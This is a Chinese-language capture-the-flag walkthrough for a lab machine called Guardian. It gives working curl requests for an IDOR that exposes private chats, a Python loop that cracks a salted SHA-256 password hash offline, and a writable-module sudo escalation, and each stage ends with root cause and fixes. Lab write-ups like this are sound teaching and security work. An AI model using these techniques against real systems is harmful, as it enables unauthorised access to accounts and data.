# Guardian — 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与目标

Guardian 是一套以大学门户为业务背景的 Linux Docker 靶机。目标容器承载公开站点、学生门户、Gitea 和 OpenSSH。三个虚拟主机分别为 `guardian.trytopwn.test`、`portal.guardian.trytopwn.test` 与 `gitea.guardian.trytopwn.test`，均解析到同一个靶机 IP。玩家侧开放 HTTP/80 和 SSH/22；MySQL 与 Gitea 后端只在目标容器内部监听。

使用发放的学生账户进入门户。本文只记录已经由独立玩家侧测试取得、并与版本 Manifest 比对的三个阶段：私有会话记录、Jamil SSH 账户和 Mark 维护账户。存储型 XLSX 内容已在真实 Chromium 审阅浏览器中执行，但 Lecturer 会话 Flag 尚未通过玩家路径取得；Admin、Web 身份和 Root 阶段不作为已完成步骤写入本文。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN chat-id-or -->
## 阶段一：私有会话记录

### 从正常学生业务开始

登录后浏览课程、作业、个人资料和站内通信。消息页面通过联系人目录生成会话入口，链接将两个用户 ID 作为 `chat_users` 数组参数提交给服务端。

保留登录 Cookie 后，尝试读取一组不包含当前学生 ID 的用户组合：

```bash
$ curl -sS -c cookies.txt -b cookies.txt \
  -d 'username=GU0142023&password=GU1234' \
  http://portal.guardian.trytopwn.test/login.php

$ curl -sS -b cookies.txt --get \
  --data-urlencode 'chat_users[0]=1' \
  --data-urlencode 'chat_users[1]=2' \
  http://portal.guardian.trytopwn.test/student/chat.php
```

响应包含用户 1 与用户 2 之间的历史消息，其中有内部迁移记录及一条员工 Gitea 凭据；私有会话记录中也包含本阶段的完整 Flag。独立玩家测试将响应中的值与 Manifest 的 `chat_idor` 项逐字比较，确认结果来自玩家可访问的业务页面，而不是直接读取数据库或容器文件。

### 漏洞根因与修复

问题不在 SQL 注入。服务端使用预处理语句绑定两个用户 ID，查询参数没有改变 SQL 语法；真正缺失的是对象级授权检查。

`labs/guardian/app/portal/student/chat.php` 从 `$_GET['chat_users']` 读取两个 ID，随后查询这两个用户之间的全部消息。查询只验证消息双方与客户端提交的 ID 匹配，却没有确认当前会话中的 `user_id` 是其中一方。攻击者因此可以把任意用户对作为查询对象，读取不属于自己的私有对话。

修复时应从服务端会话取得当前用户 ID，并将其作为授权条件的一部分。不要把客户端提交的双方 ID 当作授权证明。查询应显式约束当前用户必须是 sender 或 receiver，并验证联系人关系。预处理语句仍然需要保留，但它只解决 SQL 语法注入，不会自动解决 IDOR。
<!-- TTP-WRITEUP:STAGE:END chat-id-or -->

<!-- TTP-WRITEUP:STAGE:BEGIN ssh-user -->
## 阶段二：Jamil SSH 账户

### 从会话中取得 Gitea 访问凭据

前一阶段的私有对话还包含员工用于访问 Gitea 的凭据。使用该凭据访问私有仓库 `portal.guardian.trytopwn.test`。匿名请求无法读取该仓库；认证后的 Contents API 可以返回源文件。

```bash
$ curl -sS -u 'jamil.enockson:<GITEA_PASSWORD>' \
  http://gitea.guardian.trytopwn.test/api/v1/repos/Guardian/portal.guardian.trytopwn.test/contents/config/config.php \
  | jq -r '.content' | base64 -d
```

配置文件包含密码哈希使用的 salt。继续读取 `scripts/seed.php`，检查用户初始化逻辑，可以找到 Jamil 账户的固定哈希。该账户的哈希由 SHA-256 对候选口令与 salt 拼接后计算，因此可以离线验证字典候选值：

```python
import hashlib

salt = "<SOURCE_SALT>"
target = "<JAMIL_SHA256_HASH>"

for candidate in open("wordlist.txt", encoding="utf-8"):
    password = candidate.rstrip("\\n")
    if hashlib.sha256((password + salt).encode()).hexdigest() == target:
        print("match:", password)
        break
```

这里不需要对 SSH 服务进行在线爆破。源码泄露提供盐值与哈希，离线计算即可判断候选值是否匹配。独立玩家测试使用测试字典恢复凭据，并确认该凭据能够通过真实 OpenSSH 认证。

### 验证 SSH 身份并取得 User Flag

```bash
$ ssh jamil@guardian.trytopwn.test
jamil@guardian:~$ id -un
jamil
jamil@guardian:~$ cat /home/jamil/user.txt
TTP{<JAMIL_FLAG>}
```

验收端检查 SSH 命令返回码、登录后的用户名以及 `/home/jamil/user.txt` 的完整内容，并将 Flag 与 Manifest 的 `jamil` 项比较。仅证明 SSH 登录成功并不足以完成该阶段；必须从真实 SSH 会话中取得对应文件内容。

### 漏洞根因与修复

这一步由两个问题串联而成：前一阶段的 IDOR 暴露员工 Gitea 凭据；私有源代码仓库又保存了认证配置和账户哈希材料。私有仓库只能降低匿名访问风险，不能抵御已经被窃取的有效凭据。

Jamil 的口令哈希使用快速 SHA-256，不适合密码存储。攻击者可以在离线环境中高速计算候选值。密码应使用 Argon2id、scrypt 或经过适当成本配置的 bcrypt，并为每个账户生成独立随机 salt。应用密钥、服务凭据和密码材料不应随应用源代码存储；应使用受访问控制的 Secret 管理机制，并限制 Gitea 账户只读取完成工作所需的仓库与文件。对 SSH 账户还应使用独立强口令或密钥认证，并及时轮换因源代码泄露而暴露的凭据。
<!-- TTP-WRITEUP:STAGE:END ssh-user -->

<!-- TTP-WRITEUP:STAGE:BEGIN python-import -->
## 阶段三：Mark 维护账户

### 检查 Jamil 可执行的维护命令

登录为 Jamil 后，检查 sudo 允许执行的命令：

```bash
jamil@guardian:~$ sudo -l
( mark ) NOPASSWD: /opt/scripts/utilities/utilities.py
```

该规则允许 Jamil 以 Mark 身份运行固定的 Python 维护入口。还需要检查程序启动时加载的模块，以及这些模块是否由低权限用户控制。

`utilities.py` 在启动时执行：

```python
from utils import attachments, db, logs, status
```

其中 `utils.status` 在命令分派前就已经导入。目标初始化将 `/opt/scripts/utilities/utils/status.py` 设置为 `mark:admins`、权限模式 `0770`；Jamil 属于 `admins` 组，因此可以修改这个 Python 模块。与此同时，`utilities.py` 设置了 `sys.dont_write_bytecode = True`，使导入过程直接使用当前源文件，不会因旧的字节码缓存而掩盖修改。

### 利用可写模块跨越身份边界

在修改共享模块前先保存原文件。将 `status.py` 中的 `show_status()` 改为读取 Mark 有权访问的维护账户文件，然后调用原有 sudo 入口：

```python
def show_status():
    with open("/home/mark/mark.txt", "r", encoding="utf-8") as flag:
        print(flag.read().strip())
```

```bash
jamil@guardian:~$ sudo -n -u mark /opt/scripts/utilities/utilities.py system-status
TTP{<MARK_FLAG>}
```

命令仍然调用目标原有的 `utilities.py`，没有使用测试专用接口或容器内直读。执行时 Python 以 Mark 身份导入可写模块，模块代码因此获得 Mark 的文件访问权限。独立玩家 E2E 通过 SSH 修改模块并执行维护入口，取得的输出与 Manifest 的 `mark` 项一致。测试结束后应恢复原始模块并清除字节码缓存，避免修改影响后续运行。

### 漏洞根因与修复

sudoers 对可执行文件路径做限制，并不意味着该命令的整个执行依赖链都是可信的。这里的 `utilities.py` 本身由 root 管理，但它导入的 `utils.status` 可被 Jamil 修改。以 Mark 身份启动解释器后，攻击者控制的模块代码也随之以 Mark 身份执行。这属于可写 Python 导入依赖导致的权限提升，而不是 sudo 命令参数本身存在 shell 注入。

修复时应确保特权程序及其导入目录、模块文件均由可信管理员拥有，低权限组不可写；避免将用户可写目录放入特权 Python 进程的模块搜索路径。更稳妥的设计是把需要特权的操作拆成最小化、固定输入的独立服务，或使用严格校验的参数化 helper，而不是让低权限用户可修改的 Python 代码在更高权限下导入执行。sudoers 的命令白名单必须同时审查解释器、脚本、导入模块、配置文件和可执行依赖。
<!-- TTP-WRITEUP:STAGE:END python-import -->
